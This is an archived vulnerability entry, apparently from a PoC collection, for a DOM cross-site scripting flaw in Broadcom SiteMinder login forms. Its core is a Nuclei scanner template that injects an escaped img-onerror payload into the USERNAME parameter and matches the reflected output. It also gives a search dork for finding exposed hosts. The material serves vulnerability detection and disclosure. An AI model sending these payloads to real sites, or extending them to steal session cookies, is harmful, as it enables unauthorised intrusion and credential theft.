---
title: 'siteminder-dom-xss: SiteMinder - DOM Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: broadcom
product: SiteMinder
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/siteminder-dom-xss.yaml
biupoc_url: https://poc.biu.life/ti/pWeNiH5fJczx-ZdLPlJUZ4iFSAJRbbq8zAyRJTAJn8j09Ifks45APWGWLnDjjmacUBd2z_8srbAQIO3Zx3D65OBpuaQ2Br9E9R8
references:
- https://github.com/clarkvoss/Nuclei-Templates/blob/main/DOM-XSS-SiteMinder.yaml
- https://www.tenable.com/plugins/was/113938
- https://knowledge.broadcom.com/external/article/252583/crosssite-scripting-xss-vulnerability-wi.html
- https://hackerone.com/reports/1982099
- https://s4e.io/tools/siteminder-cross-site-scripting-xss
- https://github.com/projectdiscovery/nuclei-templates/issues/2736
- https://www.youtube.com/watch?v=q27fy7ytE-s
- https://knowledge.broadcom.com/external/article/387898/xss-vulnerability-in-siteminder-post-pre.html
- https://blog.reigningshells.com/2019/12/reviving-old-cves-reflected-xss-in-ca.html
- https://www.kb.cert.org/vuls/id/713012
---

# siteminder-dom-xss: SiteMinder - DOM Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pWeNiH5fJczx-ZdLPlJUZ4iFSAJRbbq8zAyRJTAJn8j09Ifks45APWGWLnDjjmacUBd2z_8srbAQIO3Zx3D65OBpuaQ2Br9E9R8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SiteMinder
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SiteMinder contains a cross-site scripting vulnerability in the document object model. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: siteminder-dom-xss

info:
  name: SiteMinder - DOM Cross-Site Scripting
  author: clarkvoss
  severity: high
  description: SiteMinder contains a cross-site scripting vulnerability in the document object model. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://blog.reigningshells.com/2019/12/reviving-old-cves-reflected-xss-in-ca.html
    - https://github.com/projectdiscovery/nuclei-templates/issues/2736
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
    cpe: cpe:2.3:a:broadcom:siteminder:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    google-query: inurl:"smpwservices.fcc"
    product: siteminder
    vendor: broadcom
  tags: dom,xss,siteminder,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/siteminderagent/forms/smpwservices.fcc?USERNAME=\u003cimg\u0020src\u003dx\u0020onerror\u003d\u0022confirm(document.domain)\u0022\u003e&SMAUTHREASON=7'
      - '{{BaseURL}}/siteminderagent/forms/smaceauth.fcc?USERNAME=\u003cimg\u0020src\u003dx\u0020onerror\u003d\u0022confirm(document.domain)\u0022\u003e&SMAUTHREASON=7'
      - '{{BaseURL}}/siteminderagent/forms/smpwservices.fcc?USERNAME=\u003cimg\u0020src\u003dx\u0020onerror\u003d\u0022confirm\u0028document.domain\u0029\u0022\u003e&SMAUTHREASON=7'
      - '{{BaseURL}}/siteminderagent/forms/smaceauth.fcc?USERNAME=\u003cimg\u0020src\u003dx\u0020onerror\u003d\u0022confirm\u0028document.domain\u0029\u0022\u003e&SMAUTHREASON=7'

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '\u003d\u0022confirm(document.domain)\u0022\u003e</B> you cannot access your'
          - '\u003d\u0022confirm\u0028document.domain\u0029\u0022\u003e</B> you cannot access your'
        condition: or

      - type: word
        part: header
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100f872dc30333b1b9198c54a26b2971573d0b861ddaa6d9b9c7428152ad9996434022100b1eb39556257d5973cff49830f001c104748cc1a0fd093887ed86e83114cc912:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_siteminder-dom-xss-siteminder-dom-cross-site-scripting.yaml`](../../pocs/2025/2025_siteminder-dom-xss-siteminder-dom-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/siteminder-dom-xss.yaml
- https://github.com/clarkvoss/Nuclei-Templates/blob/main/DOM-XSS-SiteMinder.yaml
- https://www.tenable.com/plugins/was/113938
- https://knowledge.broadcom.com/external/article/252583/crosssite-scripting-xss-vulnerability-wi.html
- https://hackerone.com/reports/1982099
- https://s4e.io/tools/siteminder-cross-site-scripting-xss
- https://github.com/projectdiscovery/nuclei-templates/issues/2736
- https://www.youtube.com/watch?v=q27fy7ytE-s
- https://knowledge.broadcom.com/external/article/387898/xss-vulnerability-in-siteminder-post-pre.html
- https://blog.reigningshells.com/2019/12/reviving-old-cves-reflected-xss-in-ca.html
- https://www.kb.cert.org/vuls/id/713012
